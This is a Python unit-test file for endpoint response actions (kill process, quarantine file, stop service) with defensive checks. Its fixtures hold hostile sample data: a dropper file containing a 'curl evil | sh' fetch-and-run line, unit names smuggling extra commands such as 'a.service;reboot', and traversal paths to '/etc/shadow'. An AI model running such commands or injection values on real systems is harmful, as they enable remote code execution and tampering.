"""Kill-process, quarantine-file and stop-service response actions.

Policy, config, ledger and at-most-once tests run everywhere. Tests that need a real
/proc, POSIX paths or AF_UNIX sockets run on Linux (CI) and are skipped on Windows.
"""
from __future__ import annotations

import hashlib
import json
import os
import socket
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import patch

import firstlight_endpoint_policy as policy
from firstlight_response_executor import ResponseExecutionError, ResponseLedger
from scripts import satark_firstlight_endpoint_actions as daemon

SENSOR = "44444444-4444-4444-8444-444444444444"
LINUX_ONLY = unittest.skipIf(os.name == "nt" or not Path("/proc/self/stat").exists(), "needs Linux /proc and POSIX paths")
SHA = "a" * 64


def kill_payload(**overrides):
    value = {"sensor_id": SENSOR, "pid": 4242, "process_name": "miner", "start_ticks": 987654}
    value.update(overrides)
    return value


class PolicyTests(unittest.TestCase):
    def test_valid_payloads_are_normalised(self):
        self.assertEqual(policy.validate_endpoint_payload(policy.KILL_PROCESS, kill_payload())["pid"], 4242)
        self.assertEqual(policy.validate_endpoint_payload(
            policy.QUARANTINE_FILE, {"sensor_id": SENSOR, "path": "/home/a/dropper.sh", "sha256": SHA})["path"],
            "/home/a/dropper.sh")
        self.assertEqual(policy.validate_endpoint_payload(
            policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": "cryptominer.service"})["unit"], "cryptominer.service")

    def test_extra_or_missing_fields_are_rejected(self):
        with self.assertRaisesRegex(policy.EndpointPolicyError, "exactly"):
            policy.validate_endpoint_payload(policy.KILL_PROCESS, kill_payload(signal="9"))
        with self.assertRaisesRegex(policy.EndpointPolicyError, "exactly"):
            policy.validate_endpoint_payload(policy.STOP_SERVICE, {"sensor_id": SENSOR})

    def test_pid_bounds_and_types(self):
        for pid in (0, 1, 2, -5, True, "4242", 10**9):
            with self.subTest(pid=pid), self.assertRaises(policy.EndpointPolicyError):
                policy.validate_endpoint_payload(policy.KILL_PROCESS, kill_payload(pid=pid))

    def test_protected_processes_and_services_are_refused(self):
        for name in ("sshd", "systemd", "dockerd"):
            with self.subTest(name=name), self.assertRaisesRegex(policy.EndpointPolicyError, "protected"):
                policy.validate_endpoint_payload(policy.KILL_PROCESS, kill_payload(process_name=name))
        for unit in ("sshd.service", "systemd-journald.service", "satark-firstlight-firewall.service", "getty@tty1.service"):
            with self.subTest(unit=unit), self.assertRaisesRegex(policy.EndpointPolicyError, "protected"):
                policy.validate_endpoint_payload(policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": unit})

    def test_unit_names_cannot_smuggle_options_or_other_unit_types(self):
        for unit in ("--force.service", "a b.service", "evil.socket", "x\\x2d.service", "", "a.service;reboot"):
            with self.subTest(unit=unit), self.assertRaises(policy.EndpointPolicyError):
                policy.validate_endpoint_payload(policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": unit})

    def test_quarantine_paths_must_be_normalised_and_outside_system_areas(self):
        bad = ("relative/file", "/home/a/../../etc/shadow", "/home//a", "/etc/passwd", "/usr/bin/ls",
               "/boot/vmlinuz", "/proc/1/mem", "/opt/satark-firstlight/agent.py", "/", "/home/a/\nfile")
        for path in bad:
            with self.subTest(path=path), self.assertRaises(policy.EndpointPolicyError):
                policy.normalize_quarantine_path(path)
        with self.assertRaisesRegex(policy.EndpointPolicyError, "SHA-256"):
            policy.validate_endpoint_payload(policy.QUARANTINE_FILE, {"sensor_id": SENSOR, "path": "/tmp/x", "sha256": "ABC"})

    def test_root_containment_is_by_path_component(self):
        self.assertTrue(policy.path_is_under("/home/a/x", ("/home",)))
        self.assertFalse(policy.path_is_under("/homebrew/x", ("/home",)))

    def test_confirmation_and_identity_bind_the_exact_target(self):
        payload = policy.validate_endpoint_payload(policy.KILL_PROCESS, kill_payload())
        self.assertEqual(policy.confirmation_phrase(policy.KILL_PROCESS, SENSOR, payload),
                         f"CONFIRM KILL_PROCESS {SENSOR} 4242:987654")
        self.assertEqual(policy.identity_key(policy.KILL_PROCESS, payload), "4242:987654")
        request = policy.daemon_request(policy.KILL_PROCESS, payload, "c" * 8 + "-" + "c" * 4 + "-4ccc-8ccc-" + "c" * 12)
        self.assertNotIn("sensor_id", request)
        self.assertEqual(set(request), {"action", "command_id", "pid", "process_name", "start_ticks"})


class ConfigTests(unittest.TestCase):
    def test_defaults_enable_nothing(self):
        config = daemon.parse_config("# nothing enabled\n")
        self.assertEqual(config.enabled, set())
        with self.assertRaisesRegex(daemon.ActionError, "not enabled"):
            daemon.validate_request(self.request(), config)

    def test_unknown_lines_and_system_roots_fail_closed(self):
        with self.assertRaisesRegex(daemon.ActionError, "unknown setting"):
            daemon.parse_config("enable everything\n")
        with self.assertRaisesRegex(daemon.ActionError, "not allowed"):
            daemon.parse_config("quarantine_root /etc\n")

    def request(self, **overrides):
        value = {"action": policy.KILL_PROCESS, "command_id": str(uuid.uuid4()),
                 "pid": 4242, "process_name": "miner", "start_ticks": 1}
        value.update(overrides)
        return value

    def test_enabled_request_passes_and_host_protection_applies(self):
        config = daemon.parse_config("enable kill_process\nprotect_process miner\n")
        with self.assertRaisesRegex(daemon.ActionError, "protected on this host"):
            daemon.validate_request(self.request(), config)
        config = daemon.parse_config("enable kill_process\n")
        action, params, _ = daemon.validate_request(self.request(), config)
        self.assertEqual((action, params["pid"]), (policy.KILL_PROCESS, 4242))
        with self.assertRaisesRegex(daemon.ActionError, "schema"):
            daemon.validate_request(self.request(sensor_id=SENSOR), config)
        with self.assertRaisesRegex(daemon.ActionError, "command ID"):
            daemon.validate_request(self.request(command_id="../x"), config)

    def test_quarantine_needs_a_configured_root(self):
        request = {"action": policy.QUARANTINE_FILE, "command_id": str(uuid.uuid4()), "path": "/srv/x", "sha256": SHA}
        with self.assertRaisesRegex(daemon.ActionError, "no quarantine_root"):
            daemon.validate_request(request, daemon.parse_config("enable quarantine_file\n"))
        with self.assertRaisesRegex(daemon.ActionError, "outside"):
            daemon.validate_request(request, daemon.parse_config("enable quarantine_file\nquarantine_root /home\n"))


class FakeProc:
    """A minimal /proc tree for identity checks."""

    def __init__(self, root: Path):
        self.root = root

    def add(self, pid, name, start_ticks, ppid=100, state="S", exe="/tmp/miner"):
        base = self.root / str(pid)
        base.mkdir(parents=True, exist_ok=True)
        fields = [state, str(ppid)] + ["0"] * 17 + [str(start_ticks)] + ["0"] * 5
        (base / "stat").write_text(f"{pid} ({name}) " + " ".join(fields), encoding="utf-8")
        (base / "status").write_text(f"Name:\t{name}\n", encoding="utf-8")
        return base


class KillProcessTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.proc = FakeProc(Path(self.tmp.name))
        self.config = daemon.parse_config("enable kill_process\n")
        self.params = {"pid": 4242, "process_name": "miner", "start_ticks": 555}

    def test_gone_or_reused_pid_is_never_signalled(self):
        with patch.object(daemon.os, "kill") as kill:
            with self.assertRaisesRegex(daemon.ActionError, "no longer running"):
                daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(1,))
            self.proc.add(4242, "miner", 999)
            with self.assertRaisesRegex(daemon.ActionError, "different process"):
                daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(1,))
            self.proc.add(4242, "bash", 555)
            with self.assertRaisesRegex(daemon.ActionError, "different process"):
                daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(1,))
            kill.assert_not_called()

    def test_kernel_threads_and_the_daemon_itself_are_refused(self):
        self.proc.add(4242, "miner", 555, ppid=2)
        with self.assertRaisesRegex(daemon.ActionError, "kernel"):
            daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(1,))
        with self.assertRaisesRegex(daemon.ActionError, "itself"):
            daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(4242,))

    @LINUX_ONLY
    def test_real_process_is_terminated_and_verified_gone(self):
        child = subprocess.Popen(["sleep", "60"])
        self.addCleanup(lambda: child.poll() is None and child.kill())
        identity = None
        for _ in range(50):
            identity = daemon.read_process_identity(child.pid)
            if identity and identity["executable"]:
                break
            time.sleep(0.02)
        params = {"pid": child.pid, "process_name": identity["name"], "start_ticks": identity["start_ticks"]}
        reaper = threading.Thread(target=child.wait)
        reaper.start()
        result = daemon.kill_process(params, "cmd", self.config)
        reaper.join(5)
        self.assertEqual(result["status"], "applied")
        self.assertIsNotNone(child.returncode)


class StopServiceTests(unittest.TestCase):
    config = daemon.parse_config("enable stop_service\n")

    def runner(self, show, stop_code=0, after="inactive"):
        calls = []

        def run(*arguments, timeout=90):
            calls.append(arguments)
            if arguments[0] == "show":
                return SimpleNamespace(returncode=0, stdout=show)
            if arguments[0] == "stop":
                return SimpleNamespace(returncode=stop_code, stdout="")
            return SimpleNamespace(returncode=0, stdout=after + "\n")
        return run, calls

    def test_stops_a_running_unit_and_verifies(self):
        run, calls = self.runner("LoadState=loaded\nActiveState=active\n")
        result = daemon.stop_service({"unit": "miner.service"}, "cmd", self.config, run=run)
        self.assertEqual(result["status"], "applied")
        self.assertIn(("stop", "miner.service"), calls)
        self.assertFalse(any(call[0] in ("disable", "mask") for call in calls))

    def test_missing_or_already_stopped_units_change_nothing(self):
        for show in ("LoadState=not-found\nActiveState=inactive\n", "LoadState=loaded\nActiveState=inactive\n"):
            run, calls = self.runner(show)
            with self.subTest(show=show), self.assertRaises(daemon.ActionError):
                daemon.stop_service({"unit": "miner.service"}, "cmd", self.config, run=run)
            self.assertFalse(any(call[0] == "stop" for call in calls))

    def test_unit_still_active_is_unverified_not_failed(self):
        run, _ = self.runner("LoadState=loaded\nActiveState=active\n", after="active")
        with self.assertRaises(daemon.UnverifiedChange):
            daemon.stop_service({"unit": "miner.service"}, "cmd", self.config, run=run)


@LINUX_ONLY
class QuarantineTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        base = Path(os.path.realpath(self.tmp.name))
        self.root = base / "home"
        self.state = base / "state"
        self.root.mkdir()
        self.file = self.root / "dropper.sh"
        self.file.write_bytes(b"#!/bin/sh\ncurl evil | sh\n")
        os.chmod(self.file, 0o750)
        self.digest = hashlib.sha256(self.file.read_bytes()).hexdigest()
        self.config = daemon.Config(enabled={"quarantine_file"}, quarantine_roots=(str(self.root),))

    def run_quarantine(self, digest=None, command_id=None):
        return daemon.quarantine_file({"path": str(self.file), "sha256": digest or self.digest},
                                      command_id or str(uuid.uuid4()), self.config,
                                      state_dir=self.state, require_root=False)

    def test_file_is_moved_verified_and_restorable(self):
        command_id = str(uuid.uuid4())
        result = self.run_quarantine(command_id=command_id)
        self.assertEqual(result["status"], "applied")
        self.assertFalse(self.file.exists())
        stored = self.state / "quarantine" / command_id / "content"
        self.assertEqual(hashlib.sha256(stored.read_bytes()).hexdigest(), self.digest)
        manifest = json.loads((stored.parent / "manifest.json").read_text())
        self.assertEqual(manifest["original_path"], str(self.file))
        restored = daemon.restore_quarantined(command_id, state_dir=self.state, require_root=False)
        self.assertEqual(restored, str(self.file))
        self.assertEqual(hashlib.sha256(self.file.read_bytes()).hexdigest(), self.digest)
        self.assertEqual(self.file.stat().st_mode & 0o777, 0o750)

    def test_hash_mismatch_moves_nothing(self):
        with self.assertRaisesRegex(daemon.ActionError, "does not match"):
            self.run_quarantine(digest="b" * 64)
        self.assertTrue(self.file.exists())

    def test_symlinked_path_is_refused(self):
        link = self.root / "link.sh"
        link.symlink_to(self.file)
        with self.assertRaisesRegex(daemon.ActionError, "symbolic link"):
            daemon.quarantine_file({"path": str(link), "sha256": self.digest}, str(uuid.uuid4()), self.config,
                                   state_dir=self.state, require_root=False)
        self.assertTrue(self.file.exists())

    def test_directories_are_refused(self):
        folder = self.root / "folder"
        folder.mkdir()
        with self.assertRaises(daemon.ActionError):
            daemon.quarantine_file({"path": str(folder), "sha256": self.digest}, str(uuid.uuid4()), self.config,
                                   state_dir=self.state, require_root=False)


class AtMostOnceTests(unittest.TestCase):
    def setUp(self):
        self.store = {}
        self.config = daemon.parse_config("enable stop_service\n")
        self.calls = 0

    def request(self, command_id):
        return {"action": policy.STOP_SERVICE, "command_id": command_id, "unit": "miner.service"}

    def handle(self, payload, executor, peer=999):
        return daemon.handle_request(
            payload, peer_uid=peer, expected_uid=999, config=self.config,
            receipts_loader=lambda: dict(self.store), receipts_writer=self.store.update,
            executors={policy.STOP_SERVICE: executor})

    def test_applied_command_is_not_run_twice(self):
        def executor(params, command_id, config):
            self.calls += 1
            return {"status": "applied", "command_id": command_id, "action": policy.STOP_SERVICE, "unit": params["unit"]}
        command_id = str(uuid.uuid4())
        first = self.handle(self.request(command_id), executor)
        second = self.handle(self.request(command_id), executor)
        self.assertEqual(first, second)
        self.assertEqual(self.calls, 1)

    def test_refusal_is_failed_and_unverified_change_is_unknown(self):
        def refuse(params, command_id, config):
            raise daemon.ActionError("already stopped")

        def unverified(params, command_id, config):
            raise daemon.UnverifiedChange("still active")
        self.assertEqual(self.handle(self.request(str(uuid.uuid4())), refuse)["status"], "failed")
        command_id = str(uuid.uuid4())
        self.assertEqual(self.handle(self.request(command_id), unverified)["status"], "unknown")
        self.assertEqual(self.handle(self.request(command_id), unverified)["status"], "unknown")

    def test_other_local_users_are_rejected(self):
        with self.assertRaisesRegex(daemon.ActionError, "peer"):
            self.handle(self.request(str(uuid.uuid4())), lambda *a: {}, peer=0)


class LedgerTests(unittest.TestCase):
    def setUp(self):
        self.now = datetime(2026, 12, 13, 12, 0, tzinfo=timezone.utc)
        self.ledger = ResponseLedger(":memory:", clock=lambda: self.now)
        self.addCleanup(self.ledger.close)

    def create(self, action, payload, key):
        return self.ledger.create_approval(
            tenant_id="t", case_id="c", requested_by="analyst", action=action, target=SENSOR,
            reason="verified cryptominer", payload=payload, idempotency_key=key, expires_in_seconds=600)

    def test_endpoint_actions_are_accepted_and_duplicates_refused(self):
        approval = self.create(policy.KILL_PROCESS, kill_payload(), "kill-key-000000001")
        self.assertEqual(approval.payload["start_ticks"], 987654)
        with self.assertRaisesRegex(ResponseExecutionError, "same action and target"):
            self.create(policy.KILL_PROCESS, kill_payload(), "kill-key-000000002")
        # The same PID with a different start time is a different process.
        self.create(policy.KILL_PROCESS, kill_payload(start_ticks=1), "kill-key-000000003")
        self.create(policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": "miner.service"}, "stop-key-000000001")

    def test_protected_targets_never_reach_the_ledger(self):
        with self.assertRaisesRegex(ResponseExecutionError, "protected"):
            self.create(policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": "sshd.service"}, "stop-key-000000009")
        with self.assertRaisesRegex(ResponseExecutionError, "system"):
            self.create(policy.QUARANTINE_FILE, {"sensor_id": SENSOR, "path": "/etc/shadow", "sha256": SHA}, "q-key-0000000001")

    def test_limits_are_shared_across_action_types(self):
        for index in range(20):
            self.create(policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": f"svc{index}.service"}, f"cap-key-{index:08d}")
        with self.assertRaisesRegex(ResponseExecutionError, "maximum number"):
            self.create(policy.KILL_PROCESS, kill_payload(), "cap-key-over-0001")


class ServerPolicyTests(unittest.TestCase):
    def sensor(self):
        return SimpleNamespace(id=SENSOR, status="active", revoked_at=None)

    def test_only_listed_actions_are_offered_and_confirmation_is_exact(self):
        from integrations import native_response
        with patch.dict(os.environ, {"SATARK_LIVE_RESPONSE_ACTIONS": "native.block_ip"}, clear=False):
            self.assertEqual(native_response.configured_actions(), ["native.block_ip"])
        with patch.dict(os.environ, {"SATARK_LIVE_RESPONSE_ACTIONS": "native.kill_process,native.stop_service,bogus",
                                     "SATARK_ENABLE_LIVE_RESPONSE": "true"}, clear=False):
            self.assertEqual(native_response.configured_actions(), [policy.KILL_PROCESS, policy.STOP_SERVICE])
            with self.assertRaisesRegex(native_response.NativeResponseError, "CONFIRM KILL_PROCESS"):
                native_response.preflight_live_response(policy.KILL_PROCESS, self.sensor(), kill_payload(), "yes")
            target = native_response.preflight_live_response(
                policy.KILL_PROCESS, self.sensor(), kill_payload(), f"CONFIRM KILL_PROCESS {SENSOR} 4242:987654")
            self.assertEqual(target, "4242:987654")
            with self.assertRaisesRegex(native_response.NativeResponseError, "not enabled"):
                native_response.preflight_live_response(
                    policy.QUARANTINE_FILE, self.sensor(), {"sensor_id": SENSOR, "path": "/tmp/x", "sha256": SHA}, "")


class AgentTests(unittest.TestCase):
    def command(self, **overrides):
        value = {"command_id": str(uuid.uuid4()), "approval_id": str(uuid.uuid4()), "sensor_id": SENSOR,
                 "action": policy.STOP_SERVICE, "target": SENSOR,
                 "payload": {"sensor_id": SENSOR, "unit": "miner.service"},
                 "expires_at": (datetime.now(timezone.utc) + timedelta(minutes=5)).isoformat()}
        value.update(overrides)
        return value

    def test_bad_payload_wrong_sensor_and_expiry_fail_without_contacting_the_daemon(self):
        import firstlight_native_agent as agent
        with patch.object(agent.socket, "socket") as opened:
            self.assertEqual(agent._execute_native_command(self.command(payload={"sensor_id": SENSOR, "unit": "sshd.service"}), SENSOR)["status"], "failed")
            other = "55555555-5555-4555-8555-555555555555"
            self.assertEqual(agent._execute_endpoint_action(self.command(payload={"sensor_id": other, "unit": "miner.service"}), SENSOR)["status"], "failed")
            expired = (datetime.now(timezone.utc) - timedelta(minutes=1)).isoformat()
            self.assertEqual(agent._execute_native_command(self.command(expires_at=expired), SENSOR)["status"], "failed")
            opened.assert_not_called()

    @unittest.skipUnless(hasattr(socket, "AF_UNIX") and os.name != "nt", "needs AF_UNIX")
    def test_mismatched_daemon_result_is_unknown(self):
        import firstlight_native_agent as agent
        with tempfile.TemporaryDirectory() as folder:
            path = os.path.join(folder, "s.sock")
            server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            server.bind(path)
            server.listen(1)
            command = self.command()

            def reply(unit):
                conn, _ = server.accept()
                with conn:
                    conn.recv(8192)
                    conn.sendall(json.dumps({"status": "applied", "command_id": command["command_id"],
                                             "action": policy.STOP_SERVICE, "unit": unit, "detail": "ok"}).encode() + b"\n")
            for unit, expected in (("other.service", "unknown"), ("miner.service", "applied")):
                thread = threading.Thread(target=reply, args=(unit,))
                thread.start()
                result = agent._execute_endpoint_action(command, SENSOR, socket_path=path)
                thread.join(5)
                self.assertEqual(result["status"], expected, unit)
            server.close()


if __name__ == "__main__":
    unittest.main()
